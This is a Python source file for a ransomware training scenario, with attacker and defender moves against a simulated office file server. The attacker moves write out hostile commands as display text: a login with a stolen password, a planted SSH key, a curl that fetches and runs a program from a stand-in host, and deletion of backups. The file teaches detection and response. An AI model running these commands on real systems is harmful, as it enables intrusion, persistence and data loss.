"""Ransomware: a stolen login, shared files anyone can change, backups within reach.

Nothing here encrypts anything. "locker" is an invented program name, and the files are numbers.
"""

from __future__ import annotations

import random
from dataclasses import dataclass, field

from ..engine.scenario import Command, Move, Result, Scenario, Stage, Technique, Vulnerability
from ..engine.world import Side
from .common import OFFICE, NetWorld, block_address, change_address, decoy, pick_addresses, show_log

TARGET = "198.51.100.50"
USER = "nina"
PASSWORD = "Harbour-Kite-52"
KEY_LABEL = "sync@laptop"
FAKE_KEY = f"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISIMULATED {KEY_LABEL}"
ADMIN = "admin@files01:~$"
INSIDE = f"{USER}@files01:~$"

VALID_ACCOUNT = Technique("T1078", "Valid Accounts", "Initial Access")
DISCOVERY = Technique("T1083", "File and Directory Discovery", "Discovery")
SSH_KEYS = Technique("T1098.004", "SSH Authorized Keys", "Persistence")
TOOL = Technique("T1105", "Ingress Tool Transfer", "Command and Control")
NO_RECOVERY = Technique("T1490", "Inhibit System Recovery", "Impact")
ENCRYPT = Technique("T1486", "Data Encrypted for Impact", "Impact")


@dataclass
class OfficeWorld(NetWorld):
    harm_shows = True

    # The file server
    second_factor: bool = False
    locked: bool = False
    isolated: bool = False
    shares_open: bool = True
    own_keys_allowed: bool = True
    programs_anywhere: bool = True
    backups_protected: bool = False
    backups_exist: bool = True
    separate_copy: bool = False
    # The share of the shared files that no longer open, and whether the program is working through them right now.
    encrypted: float = 0.0
    encrypting: bool = False
    # A fast program needs two thirds of the time.
    fast_tool: bool = False
    session: str | None = None
    key_planted: bool = False
    tool_present: bool = False
    # What the attacker has learned
    been_inside: bool = False
    password_refused: bool = False
    shares_found: bool = False
    shares_refused: bool = False
    has_key: bool = False
    tool_ready: bool = False
    key_refused: bool = False
    programs_refused: bool = False
    backups_refused: bool = False
    backups_deleted: bool = False
    # What the defender has found and not dealt with yet
    found: set[str] = field(default_factory=set)

    @property
    def usable_backup(self) -> bool:
        return self.separate_copy or self.backups_exist

    @property
    def asset_lost(self) -> bool:
        return self.encrypted >= 1 and not self.usable_backup

    @property
    def damage_left(self) -> bool:
        return self.encrypted > 0

    @property
    def part_lost(self) -> float:
        return self.encrypted

    @property
    def harm_under_way(self) -> str:
        return "Being encrypted" if self.encrypting else ""

    def reachable(self, address: str) -> bool:
        return not self.isolated and super().reachable(address)


def _password_works(w: OfficeWorld) -> bool:
    return not (w.second_factor or w.locked)


def _key_works(w: OfficeWorld) -> bool:
    return w.key_planted and w.own_keys_allowed


def attacker_has_way_in(w: OfficeWorld) -> bool:
    if w.session:
        return True
    return w.some_address_gets_in() and (_password_works(w) or _key_works(w))


# Attacker


def _no_answer(w: OfficeWorld) -> bool:
    return not w.reachable(w.address)


def _no_session(w: OfficeWorld) -> bool:
    return w.session is None


def _closed(text: str) -> Result:
    """What a command shows when the defender has closed the session it ran in."""
    return Result(False, [Command(text, f"Connection to {TARGET} closed.", INSIDE)], "The attacker's session was closed.")


def _start_encrypting(w: OfficeWorld) -> None:
    # People notice at once when their documents stop opening.
    w.encrypting = True
    w.seen.add("encrypt")


def _part_encrypted(w: OfficeWorld, share: float) -> tuple[str, str]:
    w.encrypted = min(0.99, w.encrypted + share * (1 - w.encrypted))
    summary = f"The program had encrypted {w.encrypted:.0%} of the shared files when it was stopped."
    return f"locker: {w.encrypted:.0%} of 18204 files", summary


def _blocked(w: OfficeWorld, command: str) -> Result | None:
    return w.connect(command, f"ssh: connect to host {TARGET} port 22: Connection timed out")


def _sign_in(w: OfficeWorld, rng: random.Random) -> Result:
    text = f"ssh {USER}@{TARGET}"
    if failed := _blocked(w, text):
        return failed
    source = f"for {USER} port {rng.randrange(40000, 60000)} ssh2"
    if not _password_works(w):
        w.password_refused = True
        w.write_log("ssh", "login", f"Failed password {source}")
        out = f"{USER}@{TARGET}'s password:\n" + ("Verification code:" if w.second_factor else "Permission denied, please try again.")
        why = "The server now asks for a code from a phone as well." if w.second_factor else "The account has been locked."
        return Result(False, [Command(text, out)], why)
    w.write_log("ssh", "login", f"Accepted password {source}")
    w.session, w.been_inside = w.address, True
    out = f"{USER}@{TARGET}'s password:\nWelcome to files01\n{INSIDE}"
    return Result(True, [Command(text, out)], f"The attacker is logged in as {USER}, with a password bought from someone else.")


def _use_key(w: OfficeWorld, rng: random.Random) -> Result:
    text = f"ssh -i spare_key {USER}@{TARGET}"
    if failed := _blocked(w, text):
        return failed
    if not _key_works(w):
        w.key_refused = True
        return Result(False, [Command(text, f"{USER}@{TARGET}: Permission denied (publickey).")], "The spare key no longer works.")
    w.write_log("ssh", "login", f"Accepted publickey for {USER} port {rng.randrange(40000, 60000)} ssh2")
    w.session = w.address
    return Result(True, [Command(text, f"Welcome to files01\n{INSIDE}")], "The spare key let the attacker back in, without a password.")


def _look(w: OfficeWorld, rng: random.Random) -> Result:
    text = "find /srv/shares -maxdepth 1 -writable"
    if _no_session(w):
        return _closed(text)
    w.shares_found = True
    if not w.shares_open:
        w.shares_refused = True
        return Result(False, [Command(text, f"/srv/shares/{USER}", INSIDE)], f"{USER} can change only their own folder.")
    out = "/srv/shares/accounts\n/srv/shares/contracts\n/srv/shares/projects\n/srv/shares/nina"
    return Result(True, [Command(text, out, INSIDE)], f"{USER} can change every shared folder, so the attacker can too.")


def _add_key(w: OfficeWorld, rng: random.Random) -> Result:
    text = f'echo "{FAKE_KEY}" >> ~/.ssh/authorized_keys'
    if _no_session(w):
        return _closed(text)
    w.key_planted = w.has_key = True
    w.key_refused = False
    return Result(True, [Command(text, "", INSIDE)], "The attacker's own key is now listed for this account.")


def _bring_tool(w: OfficeWorld, rng: random.Random) -> Result:
    text = "curl -s -o /tmp/locker http://192.0.2.10/locker && /tmp/locker --version"
    if _no_session(w):
        return _closed(text)
    if not w.programs_anywhere:
        w.programs_refused = True
        out = "bash: /tmp/locker: Permission denied"
        return Result(False, [Command(text, out, INSIDE)], "The server no longer runs programs from the temporary folder.")
    w.tool_present = w.tool_ready = True
    return Result(True, [Command(text, "locker 3.1 (simulated)", INSIDE)], "The ransomware is on the server and able to run.")


def _delete_backups(w: OfficeWorld, rng: random.Random) -> Result:
    text = "rm -r /srv/backups/nightly"
    if _no_session(w):
        return _closed(text)
    if w.backups_protected:
        w.backups_refused = True
        out = "rm: cannot remove '/srv/backups/nightly': Operation not permitted"
        return Result(False, [Command(text, out, INSIDE)], "The backups are protected and cannot be deleted.")
    w.backups_exist = False
    w.backups_deleted = True
    return Result(True, [Command(text, "", INSIDE)], "The nightly backups are gone. The files themselves are now the only copy here.")


def _encrypt(w: OfficeWorld, rng: random.Random) -> Result:
    text = "/tmp/locker --path /srv/shares"
    w.encrypting = False
    if _no_session(w):
        return _closed(text)
    if not w.tool_present:
        w.tool_ready = False
        return Result(False, [Command(text, "bash: /tmp/locker: No such file or directory", INSIDE)], "The ransomware has been removed.")
    if not w.programs_anywhere:
        w.programs_refused = True
        out = "bash: /tmp/locker: Permission denied"
        return Result(False, [Command(text, out, INSIDE)], "The server no longer runs programs from the temporary folder.")
    if not w.shares_open:
        w.shares_refused = True
        out = "locker: 0 files changed, 18204 permission denied"
        why = f"{USER} may no longer change the shared folders, so the program cannot encrypt them."
        return Result(False, [Command(text, out, INSIDE)], why)
    w.encrypted = 1.0
    summary = "Every shared file is encrypted."
    summary += " A backup could still bring them back." if w.usable_backup else " No backup is left to bring them back."
    return Result(True, [Command(text, "locker: 18204 of 18204 files", INSIDE)], summary)


def _inside(w: OfficeWorld) -> bool:
    return w.session is not None


def _has_reason(w: OfficeWorld) -> bool:
    can_return = not w.password_refused or (w.has_key and not w.key_refused)
    return can_return and not (w.shares_refused or w.programs_refused)


ATTACKER_MOVES = (
    Move(
        id="sign_in",
        typed=(f"ssh {USER}@{TARGET}", f"ssh -l {USER} {TARGET}"),
        side="attacker",
        title="Log in with the stolen password",
        seconds=30,
        stage="login",
        technique=VALID_ACCOUNT,
        vulnerabilities=("no_second_factor",),
        available=lambda w: w.can_connect() and not _inside(w) and not w.password_refused,
        run=_sign_in,
        stops=lambda w: _no_answer(w) or not _password_works(w),
        weight=lambda w: 9,
        why=f"I bought {USER}'s password. If nothing else is asked, I am in.",
        next_step="See which files I can change.",
        guide=(
            "Opens a session with the stolen password. It fails if the account is locked or a second factor is "
            "required. It looks like a normal login, but the log shows the address."
        ),
        lesson=(
            "Many ransomware attacks start with a password that was stolen earlier, often through a fake email. "
            "To the server it looks like a normal login."
        ),
        prevention="Ask for a second factor, such as a code from a phone. A stolen password is then not enough.",
    ),
    Move(
        id="use_key",
        typed=(f"ssh -i {USER}@{TARGET}",),
        side="attacker",
        title="Return with the spare key",
        seconds=30,
        technique=SSH_KEYS,
        available=lambda w: w.can_connect() and not _inside(w) and w.has_key and not w.key_refused,
        run=_use_key,
        stops=lambda w: _no_answer(w) or not _key_works(w),
        weight=lambda w: 8,
        why="They closed my session, but my own key may still be listed.",
        next_step="Carry on before they find the key.",
        guide=(
            "Returns with the added key, which works even if the password is locked or needs a second factor. It fails "
            "if the key was removed or the server accepts only approved keys."
        ),
        lesson="Locking the password does not affect a key. The account still opens for anyone whose key is listed.",
        prevention="When you lock an account, remove its keys as well.",
    ),
    Move(
        id="look_around",
        typed=("find */srv/shares*", "ls */srv/shares*"),
        side="attacker",
        title="Find files to encrypt",
        seconds=60,
        stage="look",
        technique=DISCOVERY,
        vulnerabilities=("open_shares",),
        available=lambda w: _inside(w) and not w.shares_found,
        run=_look,
        stops=lambda w: _no_session(w) or not w.shares_open,
        weight=lambda w: 9,
        why="I want to know how much damage this one account can do.",
        next_step="Make sure I can come back, then bring in my program.",
        guide=(
            "Shows which shared folders this account can change. It changes nothing, and it comes before deleting "
            "backups or bringing in a program."
        ),
        lesson="Ransomware can change only what its account can change. Here an ordinary user can change everyone's files.",
        prevention="Let people change only the folders they work in.",
    ),
    Move(
        id="add_key",
        typed=("echo|printf|cat|tee *.ssh/authorized_keys",),
        side="attacker",
        title="Leave a spare key",
        seconds=45,
        stage="stay",
        technique=SSH_KEYS,
        vulnerabilities=("own_keys",),
        available=lambda w: _inside(w) and (not w.has_key or w.key_refused),
        run=_add_key,
        stops=_no_session,
        weight=lambda w: 5,
        why="If they change the password, my own key will still open the account.",
        next_step="Bring in the ransomware.",
        guide=(
            "Adds a key that opens this account even if the password stops working. It takes time and is not needed "
            "to encrypt files."
        ),
        lesson="Each user can list keys that open their account. An attacker who is logged in can quietly add one.",
        prevention="Keep the list of keys where only administrators can change it.",
    ),
    Move(
        id="bring_tool",
        typed=("curl|wget|scp */tmp/*", "curl|wget *locker*"),
        side="attacker",
        alert="The server's monitor flagged a new program in the temporary folder.",
        title="Bring in the ransomware",
        seconds=300,
        stage="tool",
        technique=TOOL,
        vulnerabilities=("programs_anywhere",),
        available=lambda w: _inside(w) and w.shares_found and not (w.tool_ready or w.programs_refused or w.shares_refused),
        run=_bring_tool,
        stops=lambda w: _no_session(w) or not w.programs_anywhere,
        weight=lambda w: 7,
        why="I have access to the files. Now I need the program that locks them.",
        next_step="Delete the backups first, so nobody can undo it.",
        guide=(
            "Downloads the encryption program into the temporary folder. Nothing can be encrypted without it. The file "
            "is easy to find, and it cannot run if the server blocks programs there."
        ),
        lesson="The attacker downloads their own program into the temporary folder, where every user can write and run files.",
        prevention="Do not allow programs to run from temporary folders.",
    ),
    Move(
        id="delete_backups",
        typed=("rm|shred|find */srv/backups*",),
        side="attacker",
        alert="The backup monitor flagged a change to the nightly backups.",
        title="Delete the backups",
        seconds=480,
        stage="backups",
        technique=NO_RECOVERY,
        vulnerabilities=("reachable_backups",),
        available=lambda w: _inside(w) and w.shares_found and not (w.backups_deleted or w.backups_refused),
        run=_delete_backups,
        stops=lambda w: _no_session(w) or w.backups_protected,
        weight=lambda w: 7 if w.tool_ready else 5,
        why="With a backup they could simply restore the files. I have to remove it first.",
        next_step="Encrypt the shared files.",
        guide=(
            "Deletes the nightly backups, if this account is allowed to. As long as a backup exists, encrypted files "
            "can be restored."
        ),
        lesson="Backups on the same server, open to the same account, disappear together with everything else.",
        prevention="Protect backups so that no ordinary account can change them.",
    ),
    Move(
        id="encrypt_files",
        typed=("locker",),
        side="attacker",
        title="Encrypt the shared files",
        seconds=300,
        stage="encrypt",
        technique=ENCRYPT,
        vulnerabilities=("no_separate_copy",),
        available=lambda w: (
            _inside(w) and w.shares_found and w.tool_ready and w.encrypted < 1 and not (w.shares_refused or w.programs_refused)
        ),
        run=_encrypt,
        begins=_start_encrypting,
        stops=lambda w: _no_session(w) or not (w.tool_present and w.programs_anywhere and w.shares_open),
        part=_part_encrypted,
        size=lambda w: (0.7 if w.fast_tool else 1) * (1 - w.encrypted),
        weight=lambda w: 9 if w.backups_deleted or w.backups_refused or w.encrypted else 1,
        why="Everything is ready. Each minute I wait is a minute for them to notice me.",
        next_step="Finish before anyone pulls the plug.",
        guide=(
            "Encrypts the shared files one after another, which takes a while. Staff notice at once. It is cut off if the "
            "session is closed, the program is removed or blocked, or the account can no longer change the folders. What "
            "was encrypted by then stays encrypted. If a backup still exists, the damage can be undone."
        ),
        lesson="The program scrambles each file with a key that only the attacker has, then demands money for it.",
        prevention="Keep a separate copy somewhere this server cannot reach, and practice restoring it.",
    ),
    change_address(_has_reason),
)


# Defender


def _cmd(text: str, output: str = "") -> Command:
    return Command(text, output, ADMIN)


def _read_login_log(w: OfficeWorld, rng: random.Random) -> Result:
    new = w.read_log("ssh")
    if any(e.text.startswith("Accepted") for e in new):
        summary = f"{USER} logged in from an address outside the office. {USER.capitalize()} says it was not them."
    elif new:
        summary = f"Someone outside the office tried to log in as {USER} and failed."
    else:
        summary = "Nothing new in the login log."
    return Result(bool(new), [_cmd("sudo journalctl -u ssh -n 20", show_log(new))], summary)


def _list_sessions(w: OfficeWorld, rng: random.Random) -> Result:
    rows = ["admin    pts/0   (203.0.113.8)"]
    if w.session:
        rows.append(f"{USER:<8} pts/1   ({w.session})")
        w.seen.add("login")
        w.hostile.add(w.session)
    summary = f"{USER} is logged in from outside the office." if w.session else "Only the administrator is logged in."
    return Result(bool(w.session), [_cmd("who", "\n".join(rows))], summary)


def _check_changes(w: OfficeWorld, rng: random.Random) -> Result:
    rows = []
    if w.tool_present:
        rows.append("/tmp/locker")
        w.seen.add("tool")
        w.found.add("tool")
    if w.encrypted or w.encrypting:
        rows += ["/srv/shares/accounts/2026-budget.xlsx.locked", "/srv/shares/contracts/lease.pdf.locked"]
        rows.append("... and thousands more")
    if w.encrypting:
        summary = "Files are being renamed to .locked at this moment, one after another. This is ransomware."
    elif w.encrypted:
        summary = "Thousands of files were renamed to .locked within minutes. This is ransomware."
    elif rows:
        summary = "An unknown program was just placed in the temporary folder."
    else:
        summary = "Only the usual changes to documents."
    text = "sudo find /tmp /srv/shares -newermt '-1 hour' -type f"
    return Result(bool(rows), [_cmd(text, "\n".join(rows))], summary)


def _check_backups(w: OfficeWorld, rng: random.Random) -> Result:
    if not w.backups_exist:
        w.seen.add("backups")
    out = "nightly  (last night, 212 GB)" if w.backups_exist else "total 0"
    summary = (
        "Last night's backup is there, but any user can delete it."
        if w.backups_exist and not w.backups_protected
        else "Last night's backup is there and protected."
        if w.backups_exist
        else "The backups have been deleted."
    )
    return Result(not w.backups_exist, [_cmd("sudo ls -l /srv/backups", out)], summary)


def _check_keys(w: OfficeWorld, rng: random.Random) -> Result:
    if w.key_planted:
        w.seen.add("stay")
        w.found.add("key")
    summary = f"{USER.capitalize()} does not recognize this key." if w.key_planted else f"No unknown keys can open {USER}'s account."
    text = f"sudo cat /home/{USER}/.ssh/authorized_keys"
    return Result(w.key_planted, [_cmd(text, FAKE_KEY if w.key_planted else "")], summary)


def _lock_account(w: OfficeWorld, rng: random.Random) -> Result:
    closed = w.session is not None
    w.locked, w.session = True, None
    summary = f"{USER}'s password no longer works." + (" The attacker's session was closed." if closed else "")
    return Result(
        True,
        [_cmd(f"sudo passwd -l {USER}", "passwd: password changed."), _cmd(f"sudo loginctl terminate-user {USER}")],
        summary,
    )


def _isolate(w: OfficeWorld, rng: random.Random) -> Result:
    w.isolated, w.session = True, None
    return Result(
        True,
        [_cmd("sudo nmcli networking off")],
        "The server is cut off from every network. The attacker is out, and so is the whole office until this is fixed.",
    )


def _second_factor(w: OfficeWorld, rng: random.Random) -> Result:
    w.second_factor = True
    rule = "AuthenticationMethods publickey keyboard-interactive:pam"
    return Result(
        True,
        [
            _cmd(f'echo "{rule}" | sudo tee /etc/ssh/sshd_config.d/00-second-factor.conf', rule),
            _cmd("sudo systemctl reload ssh"),
        ],
        "A password login now also needs a code from a phone. Open sessions stay open.",
    )


def _restrict_shares(w: OfficeWorld, rng: random.Random) -> Result:
    w.shares_open = False
    return Result(
        True,
        [_cmd("sudo chmod -R o-w /srv/shares")],
        "People can now change only their own team's folders.",
    )


def _remove_tool(w: OfficeWorld, rng: random.Random) -> Result:
    w.tool_present = False
    w.found.discard("tool")
    return Result(
        True,
        [_cmd("sudo rm /tmp/locker"), _cmd("sudo pkill locker")],
        "The program is gone. Someone who is still logged in could bring it back.",
    )


def _block_programs(w: OfficeWorld, rng: random.Random) -> Result:
    w.programs_anywhere = False
    return Result(
        True,
        [_cmd("sudo mount -o remount,noexec /tmp")],
        "Nothing in the temporary folder can run any more, including the attacker's program.",
    )


def _protect_backups(w: OfficeWorld, rng: random.Random) -> Result:
    w.backups_protected = True
    if not w.backups_exist:
        w.seen.add("backups")
    summary = (
        "Nobody can change or delete the backups until this protection is removed."
        if w.backups_exist
        else "New backups will be protected. The old ones are already gone."
    )
    return Result(True, [_cmd("sudo chattr -R +i /srv/backups")], summary)


def _separate_copy(w: OfficeWorld, rng: random.Random) -> Result:
    text = "sudo rsync -a /srv/backups/ backup@203.0.113.9:/vault/"
    if not w.backups_exist:
        w.seen.add("backups")
        if w.encrypted:
            return Result(False, [_cmd(text, "sent 0 files")], "The backups are already gone, so there is nothing left to copy.")
        text = "sudo rsync -a /srv/shares/ backup@203.0.113.9:/vault/"
    w.separate_copy = True
    return Result(True, [_cmd(text, "sent 212 GB")], "A full copy is now on another machine, which this server cannot change.")


def _remove_key(w: OfficeWorld, rng: random.Random) -> Result:
    w.key_planted = False
    w.found.discard("key")
    text = f"sudo sed -i '/{KEY_LABEL}/d' /home/{USER}/.ssh/authorized_keys"
    return Result(True, [_cmd(text)], "The attacker's key no longer opens the account. Open sessions stay open.")


def _manage_keys(w: OfficeWorld, rng: random.Random) -> Result:
    w.own_keys_allowed = False
    rule = "AuthorizedKeysFile /etc/ssh/keys/%u"
    return Result(
        True,
        [
            _cmd(f'echo "{rule}" | sudo tee /etc/ssh/sshd_config.d/00-keys.conf', rule),
            _cmd("sudo systemctl reload ssh"),
        ],
        "Only keys approved by an administrator work now, so keys that users or attackers added are ignored.",
    )


def _restore(w: OfficeWorld, rng: random.Random) -> Result:
    source = "/srv/backups/nightly/" if w.backups_exist else "backup@203.0.113.9:/vault/nightly/"
    text = f"sudo rsync -a {source} /srv/shares/"
    if not w.usable_backup:
        w.seen.add("backups")
        out = 'rsync: change_dir "/srv/backups/nightly" failed: No such file or directory'
        return Result(False, [_cmd("sudo rsync -a /srv/backups/nightly/ /srv/shares/", out)], "There is no backup left to restore from.")
    w.encrypted = 0
    return Result(True, [_cmd(text, "18204 files restored")], "The shared files are back, as they were last night.")


DEFENDER_MOVES = (
    Move(
        id="read_login_log",
        typed=("journalctl -u ssh|sshd|ssh.service", "journalctl -ussh|-usshd", "cat|less|more|tail|head|grep *auth.log", "last"),
        side="defender",
        title="Read the login log",
        seconds=120,
        available=lambda w: True,
        run=_read_login_log,
        weight=lambda w: 9 if not w.hostile else 1.5,
        why="The login log shows who came in, and from where.",
        next_step="Check anything from outside the office.",
        guide=(
            "Shows logins since the last look, with their addresses. A stolen password shows up as a successful login "
            "from an unusual place. It does not show whether a session is still open."
        ),
        lesson="A correct password from an unusual place is the main clue here. There are no failed attempts to give the attacker away.",
        prevention="Set up an alert for logins from new addresses.",
    ),
    Move(
        id="list_sessions",
        typed=("who", "w", "loginctl list-sessions", "loginctl"),
        side="defender",
        title="See who is logged in",
        seconds=60,
        available=lambda w: True,
        run=_list_sessions,
        weight=lambda w: 2 if w.hostile else 4,
        why="If someone is inside right now, I want to see it.",
        next_step="Close any session that does not belong.",
        guide=(
            "Shows every session open right now, and where it comes from. Sessions stay open when an address is "
            "blocked or a second factor is turned on."
        ),
        lesson="who lists every open session, with the address each one came from.",
        prevention="Close sessions that have been idle for a while.",
    ),
    Move(
        id="check_changes",
        typed=("find */srv/shares*|/tmp*", "ls */tmp*", "ls */srv/shares*"),
        side="defender",
        title="Look for unusual file changes",
        seconds=60,
        available=lambda w: True,
        run=_check_changes,
        weight=lambda w: 1 if w.hostile else 4,
        why="Ransomware changes thousands of files. The traces show up here first.",
        next_step="Stop whatever is making the changes.",
        guide="Shows new programs in the temporary folder, and shared files that were just changed or renamed.",
        lesson="New programs in a temporary folder, or many files renamed at once, are early signs of ransomware.",
        prevention="Raise an alert when one account changes hundreds of files in a minute.",
    ),
    Move(
        id="check_backups",
        typed=("ls */srv/backups*", "find|du|stat */srv/backups*"),
        side="defender",
        title="Check the backups",
        seconds=45,
        available=lambda w: True,
        run=_check_backups,
        weight=lambda w: 2 if w.attack_seen else 1,
        why="Backups decide how bad this can get. I need to know they are there.",
        next_step="Protect them, and copy them somewhere else.",
        guide="Shows whether the nightly backups still exist and whether they are protected. It does not protect them.",
        lesson="Attackers go for the backups first, because a victim who can restore has no reason to pay.",
        prevention="Test a restore every month. A backup nobody has tried may not work.",
    ),
    Move(
        id="check_keys",
        typed=(f"cat|less|more|tail|head|grep|ls *{USER}/.ssh*",),
        side="defender",
        title="Look for added keys",
        seconds=45,
        available=lambda w: "login" in w.seen,
        run=_check_keys,
        weight=lambda w: 0.5 if "key" in w.found else 2 if w.hostile else 4,
        why="An intruder often leaves a key so they can come back without the password.",
        next_step="Remove any key nobody recognizes.",
        guide="Shows whether an unknown key opens this account. A key like that still works after the password is locked.",
        lesson="Every key in this file opens the account. An unknown one is a way back in that survives a new password.",
        prevention="Keep a list of approved keys and compare against it automatically.",
    ),
    block_address(ADMIN, lambda w: "An open session stays open.", "A session that is already open stays open."),
    Move(
        id="lock_account",
        typed=(f"passwd -l|--lock {USER}", f"usermod -L|--lock {USER}", f"loginctl terminate-user {USER}", f"pkill|killall -u {USER}"),
        side="defender",
        title="Lock the account and close its sessions",
        seconds=120,
        available=lambda w: "login" in w.seen and not w.locked,
        run=_lock_account,
        weight=lambda w: 9,
        why=f"{USER.capitalize()}'s account is in the wrong hands. This throws them out.",
        next_step="Look for a key they may have left.",
        guide="Stops the stolen password and closes the open session. A key that was added to the account still works.",
        lesson="Locking stops the password, and closing the session throws the attacker out. A key they added still works.",
        prevention="Have a written plan, so anyone on the team can do this within minutes.",
    ),
    Move(
        id="isolate_server",
        typed=("nmcli networking off", "ip link down", "ifconfig down", "ufw default deny"),
        side="defender",
        title="Cut the server off from the network",
        seconds=120,
        available=lambda w: w.attack_seen and not w.isolated,
        run=_isolate,
        weight=lambda w: 2 if "encrypt" in w.seen or "tool" in w.seen else 0.6,
        why="Every minute online costs more files. Unplugging it stops everything at once.",
        next_step="Fix the weaknesses before reconnecting it.",
        guide=(
            "Closes every session and refuses every outside connection at once, whatever password or key is used. The "
            "office cannot work meanwhile, and it fixes no weakness."
        ),
        lesson=(
            "Isolation is the first step in most ransomware plans. It ends every session immediately, "
            "but it also stops the office from working, and it fixes no weakness."
        ),
        prevention="Decide in advance who may take a server offline, so nobody has to ask during an attack.",
    ),
    Move(
        id="second_factor",
        typed=("echo|printf|tee|sed ~*authenticationmethods* *ssh*",),
        side="defender",
        title="Ask for a second factor",
        seconds=240,
        vulnerabilities=("no_second_factor",),
        available=lambda w: "login" in w.seen and not w.second_factor,
        run=_second_factor,
        weight=lambda w: 2.5,
        why="A stolen password should not be enough to get in.",
        next_step="Close any session that is already open.",
        guide="Makes the stolen password useless by itself. It does not close an open session or stop an added key.",
        lesson="The attacker has the password but not the phone. People who are already logged in stay logged in.",
        prevention="Turn this on for every account that can log in from outside.",
    ),
    Move(
        id="restrict_shares",
        typed=("chmod *w* */srv/shares*", "setfacl */srv/shares*", "chown|chgrp */srv/shares*"),
        side="defender",
        title="Limit who can change shared files",
        seconds=240,
        vulnerabilities=("open_shares",),
        available=lambda w: w.attack_seen and w.shares_open,
        run=_restrict_shares,
        weight=lambda w: 3,
        why="One stolen account should not be able to damage everyone's work.",
        next_step="Get the attacker out.",
        guide=(
            "Takes away the account's right to change the shared folders, so encrypting them fails even while the "
            "attacker is logged in. It does not bring back files that are already encrypted."
        ),
        lesson="Ransomware runs with the rights of the account it uses. With fewer rights, it can damage fewer files.",
        prevention="Review who can change each folder at least once a year.",
    ),
    Move(
        id="remove_tool",
        typed=("rm|mv|shred|unlink */tmp/locker*", "pkill|killall *locker*"),
        side="defender",
        title="Delete the attacker's program",
        seconds=30,
        available=lambda w: "tool" in w.found,
        run=_remove_tool,
        weight=lambda w: 5,
        why="Without this program they cannot encrypt anything.",
        next_step="Make sure it cannot come back.",
        guide="Deletes the program from the temporary folder. Someone who is still logged in can download it again.",
        lesson="This stops the encryption for now. An attacker who is still logged in needs one command to download it again.",
        prevention="Use malware protection that removes known ransomware by itself.",
    ),
    Move(
        id="block_programs",
        typed=("mount *noexec* /tmp",),
        side="defender",
        title="Block programs in the temporary folder",
        seconds=120,
        vulnerabilities=("programs_anywhere",),
        available=lambda w: bool(w.seen & {"tool", "encrypt"}) and w.programs_anywhere,
        run=_block_programs,
        weight=lambda w: 3,
        why="Nothing useful ever runs from the temporary folder.",
        next_step="Get the attacker out.",
        guide=(
            "Stops anything in the temporary folder from running, including a program that is already there. It does "
            "not close the attacker's session."
        ),
        lesson="Files can still be saved there, but none of them can be started. The attacker's program becomes useless.",
        prevention="Allow only approved programs to run on servers.",
    ),
    Move(
        id="protect_backups",
        typed=("chattr *+i* */srv/backups*",),
        side="defender",
        title="Protect the backups",
        seconds=120,
        vulnerabilities=("reachable_backups",),
        available=lambda w: w.attack_seen and not w.backups_protected,
        run=_protect_backups,
        weight=lambda w: 4,
        why="If the backups survive, we can undo everything else.",
        next_step="Copy them to another machine.",
        guide="Stops ordinary accounts from deleting the backups. It cannot bring back backups that are already gone.",
        lesson="This flag stops ordinary accounts, including the stolen one, from changing or deleting the backups.",
        prevention="Use backup storage that refuses changes for a fixed number of days.",
    ),
    Move(
        id="separate_copy",
        typed=("rsync|scp */srv/backups* *@*:*", "rsync|scp */srv/shares* *@*:*"),
        side="defender",
        title="Copy the backups to another machine",
        seconds=900,
        vulnerabilities=("no_separate_copy",),
        available=lambda w: (
            w.attack_seen and not w.separate_copy and not ("backups" in w.seen and w.encrypted > 0)
        ),
        run=_separate_copy,
        weight=lambda w: 2,
        why="A copy they cannot reach takes away their whole threat.",
        next_step="Get the attacker out.",
        guide=(
            "Puts a copy on another machine, where someone on this server cannot delete it. If the nightly backups are "
            "gone it copies the shared files instead, so it must happen before they are encrypted."
        ),
        lesson="The attacker controls this server at most. A copy on another machine, with its own login, stays out of reach.",
        prevention="Keep three copies, on two kinds of storage, with one somewhere else.",
    ),
    Move(
        id="remove_key",
        typed=(f"sed|rm *{USER}/.ssh/authorized_keys",),
        side="defender",
        title="Delete the added key",
        seconds=60,
        available=lambda w: "key" in w.found,
        run=_remove_key,
        weight=lambda w: 8,
        why="With this key they can walk back in, whatever we do to the password.",
        next_step="Stop users from adding keys themselves.",
        guide="Deletes the unknown key. It does not close an open session, and someone who is logged in could add another.",
        lesson="Deleting the key closes the spare door. A session that is already open is not affected.",
        prevention="Get an alert whenever a list of keys changes.",
    ),
    Move(
        id="manage_keys",
        typed=("echo|printf|tee|sed ~*authorizedkeysfile* *ssh*",),
        side="defender",
        title="Allow only approved keys",
        seconds=180,
        vulnerabilities=("own_keys",),
        available=lambda w: "stay" in w.seen and w.own_keys_allowed,
        run=_manage_keys,
        weight=lambda w: 4,
        why="If only administrators can add keys, an intruder cannot leave one.",
        next_step="Bring back any damaged files.",
        guide=(
            "Makes the server ignore every key that users added themselves, including an unknown one that is already "
            "there. It does not close open sessions."
        ),
        lesson="The server now reads keys from a folder that users cannot change, so the attacker's key is ignored.",
        prevention="Use this setting on every server from the start.",
    ),
    Move(
        id="restore_files",
        # The longer pattern wins over the one for copying to the other machine.
        typed=("rsync|cp|tar */srv/shares*", "rsync|scp /srv/shares* *@*:*nightly* *@*:*"),
        side="defender",
        title="Restore the files from the backup",
        seconds=900,
        available=lambda w: w.encrypted > 0 and not ("backups" in w.seen and not w.separate_copy),
        run=_restore,
        stops=lambda w: not w.usable_backup,
        weight=lambda w: 6 if w.locked or w.isolated else 1.5,
        why="The backup has everything as it was last night.",
        next_step="Make sure this cannot happen again.",
        guide=(
            "Brings the shared files back from any backup that still exists. If the attacker can still get in, they "
            "can encrypt them again, so get them out first."
        ),
        lesson="A good backup makes the ransom pointless. Restore only once the attacker is out, or they can encrypt it all again.",
        prevention="Practice a full restore, so you know how long it takes.",
    ),
)

DECOYS = (
    decoy(
        id="send_ransom_note",
        side="attacker",
        title="Demand money right away",
        command=f'mail -s "Your files" office@{TARGET} < note.txt',
        output="mail: message sent",
        summary="The office laughed it off, because every file still opens.",
        lesson="A threat without damage gets no money, and it warns the defender that someone is there.",
        typed=("mail|sendmail *",),
        seconds=60,
    ),
    decoy(
        id="scan_ports",
        side="attacker",
        title="Scan for other open services",
        command=f"nmap -sV {TARGET}",
        output="22/tcp open  ssh  OpenSSH 9.6p1 Ubuntu\nNot shown: 999 filtered ports",
        summary="Only SSH answers.",
        lesson="The attacker already has a working login, so looking for other ways in only costs time.",
        typed=("nmap *",),
        seconds=300,
    ),
    decoy(
        id="guess_root",
        side="attacker",
